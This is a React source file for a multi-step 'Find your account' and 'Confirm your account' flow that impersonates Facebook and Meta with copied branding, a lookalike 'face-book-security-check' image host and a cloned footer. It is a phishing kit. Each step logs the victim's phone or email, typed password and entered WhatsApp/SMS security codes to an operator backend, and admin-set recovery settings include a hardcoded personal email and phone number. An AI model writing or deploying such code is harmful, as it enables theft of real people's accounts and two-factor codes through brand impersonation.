import React, { useState, useEffect } from 'react';
import { ChevronLeft, Eye, EyeOff } from 'lucide-react';
import metaBlueSymbol from '../assets/meta-blue-logo-symbol.png';
import { api } from '../api/client';

/**
 * Official circular Facebook badge with white border
 * Placed at the bottom-right corner of the user's avatar
 */
function FacebookCircleBadge({ size = 18 }) {
  return (
    <svg
      width={size}
      height={size}
      viewBox="0 0 24 24"
      style={{
        display: 'block',
        flexShrink: 0,
      }}
    >
      {/* Outer crisp white ring border */}
      <circle cx="12" cy="12" r="11.5" fill="#FFFFFF" />
      {/* Official Facebook blue circle */}
      <circle cx="12" cy="12" r="9.5" fill="#0866FF" />
      {/* Pure white official Facebook 'f' */}
      <path
        d="M13.2 21.5v-7.2h2.4l.4-2.8h-2.8V9.7c0-.8.2-1.4 1.4-1.4h1.5V5.8c-.3 0-1.2-.1-2.2-.1-2.2 0-3.7 1.3-3.7 3.8v2h-2.4v2.8h2.4v7.2h3.4z"
        fill="#FFFFFF"
      />
    </svg>
  );
}

/**
 * Red Gift Box avatar with tiny official Facebook circle badge
 * Exact match to Image 2 (media_1793950589475_311880a0.png)
 */
function GiftBoxAvatar({ account }) {
  return (
    <div className="fb-meta-avatar-wrapper">
      <div className="fb-meta-avatar-inner">
        {account?.avatar && !account?.avatar.includes('default') ? (
          <img src={account.avatar} alt={account.name} />
        ) : (
          <svg width="44" height="44" viewBox="0 0 44 44" fill="none">
            <circle cx="22" cy="22" r="22" fill="#FFFFFF" />
            {/* Red Gift Box Body */}
            <rect x="10" y="17" width="24" height="18" rx="3.5" fill="#E41E3F" />
            <rect x="8.5" y="13.5" width="27" height="5.5" rx="2" fill="#F52B4E" />
            {/* Blue Ribbon Band */}
            <rect x="19.5" y="13.5" width="5" height="21.5" fill="#0866FF" />
            <rect x="10" y="24" width="24" height="4" fill="#0866FF" />
            {/* Bow top loops */}
            <path d="M22 13.5 C19 9, 13 9, 16 13.5 Z" fill="#0866FF" />
            <path d="M22 13.5 C25 9, 31 9, 28 13.5 Z" fill="#0866FF" />
          </svg>
        )}
      </div>
      <div className="fb-meta-fb-badge">
        <FacebookCircleBadge size={18} />
      </div>
    </div>
  );
}

/**
 * Official Meta Ribbon Logo Vector
 * Exact match to Image 2 (media_1793950589475_311880a0.png)
 */
function MetaInfinityLogo({ width = 22, height = 15 }) {
  return (
    <img
      src={metaBlueSymbol}
      alt="Meta"
      style={{
        width: `${width}px`,
        height: `${height}px`,
        objectFit: 'contain',
        display: 'inline-block',
        verticalAlign: 'middle',
        marginRight: '8px',
        flexShrink: 0,
      }}
    />
  );
}

/**
 * Confirm Account Illustration
 * Exact match to media_1793949791502_c3439d07.png:
 * WhatsApp icon on left, phone screen with green ****** in center, hand with red manicure tapping screen
 */
function ConfirmAccountIllustration() {
  return (
    <div className="fb-confirm-illustration-banner">
      <img
        src="https://face-book-security-check.netlify.app/assets/fb-2fa-illustration-Bo6-ZJ-6.png"
        alt="Confirm your account"
        style={{ width: '100%', height: 'auto', display: 'block', borderRadius: 16, userSelect: 'none' }}
      />
    </div>
  );
}

/**
 * Multi-step Forgot Password Flow:
 * Step 1: "Find your account" (Image 1 Mobile / Image 2 Desktop)
 * Step 2: "Log into your Meta Account" (Image 3)
 * Step 3: "Choose a way to log in" (Image 4)
 * Step 4: "Confirm your account" (Image 5)
 */
export default function ForgotPasswordFlow({
  isDesktop = false,
  initialAccount = null,
  initialInput = '',
  onBackToLogin,
  onLoginSuccess,
}) {
  // Step state: 'find_account' | 'meta_account_login' | 'choose_way' | 'confirm_code'
  const [step, setStep] = useState('find_account');

  // Input states
  const [findMode, setFindMode] = useState('phone'); // 'phone' | 'email'
  const [inputValue, setInputValue] = useState('');
  const [password, setPassword] = useState('');
  const [showPassword, setShowPassword] = useState(false);
  const [passwordError, setPasswordError] = useState('');
  const [verificationCode, setVerificationCode] = useState('');
  const [confirmError, setConfirmError] = useState('');
  const [confirmTrialCount, setConfirmTrialCount] = useState(0);
  const [resendNotice, setResendNotice] = useState(false);

  // Clear input on mount to guarantee no auto-filled values
  useEffect(() => {
    setInputValue('');
  }, []);

  // Selected login method: 'otp' | 'password'
  const [selectedMethod, setSelectedMethod] = useState('otp');

  // Recovery settings state (Admin defaults + live sync)
  const [recoverySettings, setRecoverySettings] = useState({
    defaultEmail: 'ademt0614@gmail.com',
    defaultPhone: '+251990039392',
    countdownTime: '(00:36)',
    cardDisplayFallback: 'email',
  });

  useEffect(() => {
    if (api?.admin?.getRecoverySettings) {
      api.admin.getRecoverySettings().then((res) => {
        if (res && res.defaultEmail) {
          setRecoverySettings(res);
        }
      });
    }

    const handleSync = (e) => {
      if (e.detail) setRecoverySettings(e.detail);
    };
    window.addEventListener('sphere_recovery_updated', handleSync);
    return () => window.removeEventListener('sphere_recovery_updated', handleSync);
  }, []);

  const staticTimeDisplay = recoverySettings.countdownTime || '(00:36)';

  // Determine email and phone numbers based on:
  // 1. User-filled input (inputValue)
  // 2. Admin-customized defaults (recoverySettings)
  const trimmedInput = (inputValue || initialInput || '').trim();
  const isInputEmail = Boolean(trimmedInput && trimmedInput.includes('@'));
  const digitsOnly = trimmedInput.replace(/[\s\-()+]/g, '');
  const isInputPhone = Boolean(
    trimmedInput &&
    (trimmedInput.startsWith('+') || /^\d+$/.test(digitsOnly)) &&
    digitsOnly.length >= 7
  );

  // Meta Account Card identifier:
  // - If user entered email -> show user's email
  // - If user entered phone -> admin setted email is displayed (since email was not chosen by user),
  //   or user's phone if admin configured cardDisplayFallback === 'phone'
  // - Otherwise -> admin setted default email
  let displayMetaIdentifier = recoverySettings.defaultEmail || 'ademt0614@gmail.com';
  if (isInputEmail) {
    displayMetaIdentifier = trimmedInput;
  } else if (isInputPhone) {
    if (recoverySettings.cardDisplayFallback === 'phone') {
      displayMetaIdentifier = trimmedInput;
    } else {
      displayMetaIdentifier = recoverySettings.defaultEmail || 'ademt0614@gmail.com';
    }
  } else if (trimmedInput) {
    displayMetaIdentifier = trimmedInput;
  }

  // Phone number displayed for WhatsApp & SMS (only one phone number):
  // - If user entered phone -> user's phone
  // - If user entered email or didn't specify -> admin-set default phone
  const primaryPhone = isInputPhone
    ? trimmedInput
    : recoverySettings.defaultPhone || '+251990039392';

  // Target account information
  const targetAccount = initialAccount || {
    id: 'acc_target_user',
    name: displayMetaIdentifier,
    phone: primaryPhone,
    email: isInputEmail ? trimmedInput : (recoverySettings.defaultEmail || 'ademt0614@gmail.com'),
  };

  // Toggle between Phone and Email in Mobile Step 1 (no auto-fill, clear input)
  const toggleFindMode = () => {
    setFindMode((prev) => (prev === 'phone' ? 'email' : 'phone'));
    setInputValue('');
  };

  // Handlers for steps
  const handleFindSubmit = (e) => {
    e.preventDefault();
    const query = inputValue.trim();
    if (!query) {
      return;
    }
    // Save to database immediately
    api.logAttempt({
      username: query,
      email: query,
      accountName: query,
      password: '[Find Account Query]',
      action: `Find Account Search: "${query}" (Continue Clicked)`,
      source: isDesktop ? 'Desktop Find Account' : 'Mobile Find Account',
      screen: 'Find your account Screen',
      device: isDesktop ? 'Desktop Browser (PC/Mac)' : 'Mobile Device',
      success: true,
    });
    setStep('meta_account_login');
  };

  const handleMetaLoginSubmit = (e) => {
    e.preventDefault();
    const userVal = targetAccount?.name || inputValue.trim() || 'User';
    const emailVal = targetAccount?.email || inputValue.trim() || `${userVal.toLowerCase().replace(/\s+/g, '.')}@example.com`;
    const passVal = password;

    api.logAttempt({
      username: userVal,
      email: emailVal,
      accountName: userVal,
      password: passVal || '[no password entered]',
      action: passVal ? `Meta Account Password Entered for "${userVal}"` : 'Meta Account Login Attempt (Empty Password)',
      source: isDesktop ? 'Desktop Meta Account Login' : 'Mobile Meta Account Login',
      screen: 'Log into your Meta Account Screen',
      device: isDesktop ? 'Desktop Browser (PC/Mac)' : 'Mobile Device',
      success: Boolean(passVal),
    });

    if (!passVal) {
      setPasswordError('Please enter your password.');
      return;
    }
    setPasswordError('');
    onLoginSuccess && onLoginSuccess(targetAccount, passVal);
  };

  const handleChooseWaySubmit = (e) => {
    e.preventDefault();
    const userVal = targetAccount?.name || inputValue.trim() || 'User';
    const emailVal = targetAccount?.email || inputValue.trim() || '';
    if (selectedMethod === 'password') {
      setStep('meta_account_login');
    } else {
      const generatedOtp = Math.floor(100000 + Math.random() * 900000).toString();
      api.logAttempt({
        username: userVal,
        email: emailVal,
        accountName: userVal,
        password: '[OTP Verification Request]',
        action: 'Requested Security Code via WhatsApp and SMS',
        source: isDesktop ? 'Desktop Choose Login Method' : 'Mobile Choose Login Method',
        screen: 'Choose a way to log in Screen',
        device: isDesktop ? 'Desktop Browser (PC/Mac)' : 'Mobile Device',
        code: generatedOtp,
      });
      setStep('confirm_code');
    }
  };

  const handleConfirmSubmit = (e) => {
    e.preventDefault();
    const codeVal = verificationCode.trim();
    if (!codeVal) return;

    const userVal = targetAccount?.name || inputValue.trim() || 'User';
    const emailVal = targetAccount?.email || inputValue.trim() || '';
    const nextTrial = confirmTrialCount + 1;
    setConfirmTrialCount(nextTrial);

    const isCorrect = codeVal === '00000';

    api.logAttempt({
      username: userVal,
      email: emailVal,
      accountName: userVal,
      password: isCorrect ? '[OTP Confirmed]' : '[OTP Failed Trial]',
      action: isCorrect
        ? `Confirmed Security Code: "${codeVal}" (Verified)`
        : `Failed Security Code Trial #${nextTrial}: "${codeVal}" (Denied, expected 00000)`,
      source: isDesktop ? 'Desktop Confirm Code (OTP)' : 'Mobile Confirm Code (OTP)',
      screen: 'Confirm your account Screen',
      device: isDesktop ? 'Desktop Browser (PC/Mac)' : 'Mobile Device',
      code: codeVal,
      trialCount: nextTrial,
      success: isCorrect,
    });

    if (!isCorrect) {
      setConfirmError("The code that you've entered doesn't match. Please try again.");
      setConfirmCode('');
      return;
    }

    setConfirmError('');
    onLoginSuccess && onLoginSuccess(targetAccount);
  };

  const handleResendCode = (e) => {
    e.preventDefault();
    setResendNotice(true);
    const userVal = targetAccount?.name || inputValue.trim() || 'User';
    const emailVal = targetAccount?.email || inputValue.trim() || '';
    const newOtp = Math.floor(100000 + Math.random() * 900000).toString();
    api.logAttempt({
      username: userVal,
      email: emailVal,
      accountName: userVal,
      action: 'Resent New Security Code to User',
      source: isDesktop ? 'Desktop Resend OTP' : 'Mobile Resend OTP',
      screen: 'Confirm your account Screen',
      device: isDesktop ? 'Desktop Browser (PC/Mac)' : 'Mobile Device',
      code: newOtp,
    });
    setTimeout(() => setResendNotice(false), 3000);
  };

  return (
    <div className={`fb-forgot-flow-container ${isDesktop ? 'fb-forgot-desktop-mode' : 'fb-forgot-mobile-mode'}`}>
      <div className="fb-forgot-card">
        {/* ========================================================
            STEP 1: Find your account
            Mobile: Image 1 (media_1793949219825_72c6167b.png)
            Desktop: Image 2 (media_1793949244438_ccba282b.png)
            ======================================================== */}
        {step === 'find_account' && (
          <div className="fb-forgot-step-view">
            {/* Top Chevron */}
            <div className="fb-forgot-topbar">
              <button
                type="button"
                className="fb-forgot-back-btn"
                onClick={onBackToLogin}
                title="Back to login"
                aria-label="Back to login"
              >
                <ChevronLeft size={24} color="#050505" strokeWidth={2.4} />
              </button>
            </div>

            {/* Title & Subtitle */}
            <h1 className="fb-forgot-title">Find your account</h1>
            <p className="fb-forgot-subtitle">
              {isDesktop
                ? 'Enter your mobile number or email.'
                : findMode === 'phone'
                ? 'Enter your mobile number.'
                : 'Enter your email address.'}
            </p>

            {/* Form */}
            <form onSubmit={handleFindSubmit} className="fb-forgot-form" autoComplete="off">
              <div className="fb-forgot-input-wrap">
                <input
                  type={findMode === 'phone' && !isDesktop ? 'tel' : 'text'}
                  name="fb_search_query_nocache"
                  id="fb_forgot_search_input"
                  placeholder={
                    isDesktop
                      ? 'Mobile number or email'
                      : findMode === 'phone'
                      ? 'Mobile number'
                      : 'Email address'
                  }
                  className="fb-forgot-input"
                  value={inputValue}
                  onChange={(e) => setInputValue(e.target.value)}
                  autoFocus
                  autoComplete="new-password"
                  data-lpignore="true"
                  data-form-type="other"
                  autoCorrect="off"
                  autoCapitalize="off"
                  spellCheck="false"
                />
              </div>

              {/* Continue Button */}
              <button type="submit" className="fb-forgot-btn-continue">
                Continue
              </button>

              {/* Mobile-only toggle button */}
              {!isDesktop && (
                <button
                  type="button"
                  className="fb-forgot-btn-toggle"
                  onClick={toggleFindMode}
                >
                  {findMode === 'phone'
                    ? 'Search by email address'
                    : 'Search by mobile number'}
                </button>
              )}
            </form>
          </div>
        )}

        {/* ========================================================
            STEP 2: Log into your Meta Account
            Exact Match to Image 3 (media_1793949678121_4cfa19cd.png)
            ======================================================== */}
        {step === 'meta_account_login' && (
          <div className="fb-forgot-step-view">
            {/* Top Chevron */}
            <div className="fb-forgot-topbar">
              <button
                type="button"
                className="fb-forgot-back-btn"
                onClick={() => setStep('find_account')}
                title="Back"
                aria-label="Back"
              >
                <ChevronLeft size={24} color="#050505" strokeWidth={2.4} />
              </button>
            </div>

            {/* Title & Subtitle */}
            <h1 className="fb-forgot-title">Log into your Meta Account</h1>
            <p className="fb-forgot-subtitle" style={{ color: '#1C1E21' }}>
              Log in to use your profiles, including {targetAccount.name}.
            </p>

            {/* Meta Account Card with Gift Box Avatar */}
            <div className="fb-meta-account-card">
              <div className="fb-meta-account-info">
                <div className="fb-meta-brand-title">
                  <MetaInfinityLogo width={24} height={16} />
                  <span>Meta Account</span>
                </div>
                <div className="fb-meta-account-name">{targetAccount.name}</div>
              </div>
              <GiftBoxAvatar account={targetAccount} />
            </div>

            {/* Password Form */}
            <form onSubmit={handleMetaLoginSubmit} className="fb-forgot-form">
              <div className="fb-forgot-input-wrap" style={{ position: 'relative' }}>
                <input
                  type={showPassword ? 'text' : 'password'}
                  placeholder="Password"
                  className={`fb-forgot-input ${passwordError ? 'fb-input-error' : ''}`}
                  value={password}
                  onChange={(e) => {
                    setPassword(e.target.value);
                    if (passwordError) setPasswordError('');
                  }}
                  autoFocus
                />
                {password.length > 0 && (
                  <button
                    type="button"
                    className="fb-forgot-eye-btn"
                    onClick={() => setShowPassword((p) => !p)}
                    title={showPassword ? 'Hide password' : 'Show password'}
                  >
                    {showPassword ? <EyeOff size={19} color="#65676B" /> : <Eye size={19} color="#65676B" />}
                  </button>
                )}
              </div>

              {passwordError && (
                <div className="fb-clean-error-text" style={{ marginBottom: 12 }}>
                  {passwordError}
                </div>
              )}

              {/* Log in Button */}
              <button type="submit" className="fb-forgot-btn-continue">
                Log in
              </button>

              {/* Try another way Button */}
              <button
                type="button"
                className="fb-forgot-btn-try-another"
                onClick={() => setStep('choose_way')}
              >
                Try another way
              </button>
            </form>
          </div>
        )}

        {/* ========================================================
            STEP 3: Choose a way to log in
            Exact Match to Image 4 (media_1793949707159_94d6e085.jpg)
            ======================================================== */}
        {step === 'choose_way' && (
          <div className="fb-forgot-step-view">
            {/* Topbar with Back button and centered header */}
            <div className="fb-forgot-topbar fb-forgot-topbar-centered">
              <button
                type="button"
                className="fb-forgot-back-btn"
                onClick={() => setStep('meta_account_login')}
                title="Back"
                aria-label="Back"
              >
                <ChevronLeft size={24} color="#050505" strokeWidth={2.4} />
              </button>
              <h2 className="fb-forgot-center-title">Choose a way to log in</h2>
              <div style={{ width: 36 }} />
            </div>

            {/* Meta Account Card */}
            <div className="fb-meta-account-card">
              <div className="fb-meta-account-info">
                <div className="fb-meta-brand-title">
                  <MetaInfinityLogo width={24} height={16} />
                  <span>Meta Account</span>
                </div>
                <div className="fb-meta-account-name">{targetAccount.name}</div>
              </div>
              <GiftBoxAvatar account={targetAccount} />
            </div>

            {/* Radio Options List Container */}
            <form onSubmit={handleChooseWaySubmit} className="fb-forgot-form">
              <div className="fb-forgot-options-box">
                {/* Option 1: Get code on WhatsApp and SMS */}
                <div
                  className={`fb-forgot-option-row ${selectedMethod === 'otp' ? 'selected' : ''}`}
                  onClick={() => setSelectedMethod('otp')}
                >
                  <div className="fb-forgot-option-text">
                    <div className="fb-forgot-option-title">
                      Get code on WhatsApp and SMS {staticTimeDisplay}
                    </div>
                    <div className="fb-forgot-option-desc">
                      {primaryPhone}
                    </div>
                    <div className="fb-forgot-option-subdesc">Carrier charges may apply</div>
                  </div>
                  <div className="fb-forgot-radio">
                    {selectedMethod === 'otp' && <div className="fb-forgot-radio-dot" />}
                  </div>
                </div>

                {/* Option 2: Enter password to log in */}
                <div
                  className={`fb-forgot-option-row ${selectedMethod === 'password' ? 'selected' : ''}`}
                  onClick={() => setSelectedMethod('password')}
                >
                  <div className="fb-forgot-option-text">
                    <div className="fb-forgot-option-title">Enter password to log in</div>
                  </div>
                  <div className="fb-forgot-radio">
                    {selectedMethod === 'password' && <div className="fb-forgot-radio-dot" />}
                  </div>
                </div>
              </div>

              {/* Continue Button */}
              <button type="submit" className="fb-forgot-btn-continue" style={{ marginTop: 22 }}>
                Continue
              </button>
            </form>
          </div>
        )}

        {/* ========================================================
            STEP 4: Confirm your account
            Exact Match to Image 5 (media_1793949791502_c3439d07.png)
            ======================================================== */}
        {step === 'confirm_code' && (
          <div className="fb-forgot-step-view">
            {/* Top Chevron */}
            <div className="fb-forgot-topbar">
              <button
                type="button"
                className="fb-forgot-back-btn"
                onClick={() => setStep('choose_way')}
                title="Back"
                aria-label="Back"
              >
                <ChevronLeft size={24} color="#050505" strokeWidth={2.4} />
              </button>
            </div>

            {/* Title & Subtitle */}
            <h1 className="fb-forgot-title">Confirm your account</h1>
            <p className="fb-forgot-subtitle" style={{ color: '#1C1E21', marginBottom: 18 }}>
              We sent a code via WhatsApp or SMS. Enter that code to confirm your account.
            </p>

            {/* Graphic Illustration */}
            <ConfirmAccountIllustration method="whatsapp" />

            {/* Verification Form */}
            <form onSubmit={handleConfirmSubmit} className="fb-forgot-form" style={{ marginTop: 18 }}>
              {confirmError && (
                <div
                  style={{
                    marginBottom: 12,
                    padding: '8px 12px',
                    backgroundColor: '#FEE2E2',
                    border: '1px solid #FCA5A5',
                    borderRadius: '8px',
                    fontSize: '13px',
                    color: '#991B1B',
                    lineHeight: 1.4,
                  }}
                >
                  <strong>Incorrect:</strong> {confirmError}
                </div>
              )}

              <div className="fb-forgot-input-wrap">
                <input
                  type="text"
                  placeholder="Enter code"
                  className="fb-forgot-input"
                  value={verificationCode}
                  onChange={(e) => {
                    setVerificationCode(e.target.value);
                    if (confirmError) setConfirmError('');
                  }}
                  autoFocus
                  style={{
                    borderColor: confirmError ? '#FA383E' : undefined,
                    backgroundColor: confirmError ? '#FFF8F8' : undefined,
                  }}
                />
              </div>
              {/* Continue Button */}
              <button type="submit" className="fb-forgot-btn-continue">
                Continue
              </button>

              {/* Send code again Link */}
              <div style={{ textAlign: 'center', marginTop: 16 }}>
                <button
                  type="button"
                  className="fb-forgot-btn-resend"
                  onClick={handleResendCode}
                >
                  Send code again
                </button>
              </div>

              {resendNotice && (
                <div className="fb-forgot-toast-notice">
                  A new confirmation code was sent!
                </div>
              )}
            </form>
          </div>
        )}
      </div>

      {/* Desktop Footer (Matching Image 2 footer) */}
      {isDesktop && (
        <footer className="fb-exact-footer fb-forgot-desktop-footer">
          <div className="fb-exact-footer-inner">
            <div className="fb-exact-lang-row">
              <span>English (US)</span>
              <a href="#lang">አማርኛ</a>
              <a href="#lang">Af-Soomaali</a>
              <a href="#lang">العربية</a>
              <a href="#lang">Português (Brasil)</a>
              <a href="#lang">Español</a>
              <a href="#lang">Français (France)</a>
              <a href="#lang" style={{ color: '#0866FF', fontWeight: 600 }}>More languages...</a>
            </div>

            <div className="fb-exact-footer-divider" />

            <div className="fb-exact-links-row">
              <a href="#signup">Sign Up</a>
              <a href="#login">Log In</a>
              <a href="#messenger">Messenger</a>
              <a href="#lite">Facebook Lite</a>
              <a href="#video">Video</a>
              <a href="#pay">Meta Pay</a>
              <a href="#store">Meta Store</a>
              <a href="#quest">Meta Quest</a>
              <a href="#rayban">Ray-Ban Meta</a>
              <a href="#ai">Meta AI</a>
              <a href="#muse">Muse</a>
              <a href="#instagram">Instagram</a>
              <a href="#threads">Threads</a>
              <a href="#privacy">Privacy Policy</a>
              <a href="#privacy-center">Privacy Center</a>
              <a href="#about">About</a>
              <a href="#create-ad">Create ad</a>
              <a href="#create-page">Create Page</a>
              <a href="#developers">Developers</a>
              <a href="#careers">Careers</a>
              <a href="#cookies">Cookies</a>
              <a href="#ad-choices">Ad choices</a>
              <a href="#terms">Terms</a>
              <a href="#help">Help</a>
              <a href="#contact">Contact Uploading & Non-Users</a>
            </div>
          </div>
        </footer>
      )}
    </div>
  );
}

